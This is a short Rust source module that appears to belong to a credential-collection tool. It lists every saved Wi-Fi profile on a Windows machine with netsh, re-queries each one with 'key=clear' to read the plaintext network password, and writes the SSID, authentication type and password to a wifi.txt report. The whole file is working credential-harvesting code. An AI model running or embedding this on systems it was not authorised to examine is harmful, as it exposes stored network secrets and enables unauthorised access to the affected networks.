//! Saved Wi-Fi profiles with cleartext keys via netsh.

use std::path::Path;
use std::process::Command;

use crate::util;

fn netsh(args: &[&str]) -> String {
    match Command::new("netsh").args(args).output() {
        Ok(out) => String::from_utf8_lossy(&out.stdout).to_string(),
        Err(_) => String::new(),
    }
}

fn after_colon(line: &str) -> Option<String> {
    line.split_once(':').map(|(_, rest)| rest.trim().to_string()).filter(|s| !s.is_empty())
}

pub fn extract(out_dir: &Path) -> usize {
    let listing = netsh(&["wlan", "show", "profiles"]);
    let mut names: Vec<String> = Vec::new();
    for line in listing.lines() {
        if line.contains("All User Profile") {
            if let Some(name) = after_colon(line) {
                if name != "All User Profile" && !names.contains(&name) {
                    names.push(name);
                }
            }
        }
    }
    let mut rows = Vec::new();
    for name in names {
        let dump = netsh(&["wlan", "show", "profile", &name, "key=clear"]);
        let mut password = String::new();
        let mut auth = String::new();
        for line in dump.lines() {
            if line.contains("Key Content") {
                password = after_colon(line).unwrap_or_default();
            } else if line.contains("Authentication") {
                auth = after_colon(line).unwrap_or_default();
            }
        }
        rows.push(vec![name, auth, password]);
    }
    util::append_report(&out_dir.join("wifi.txt"), "ssid\tauth\tpassword", &rows)
}
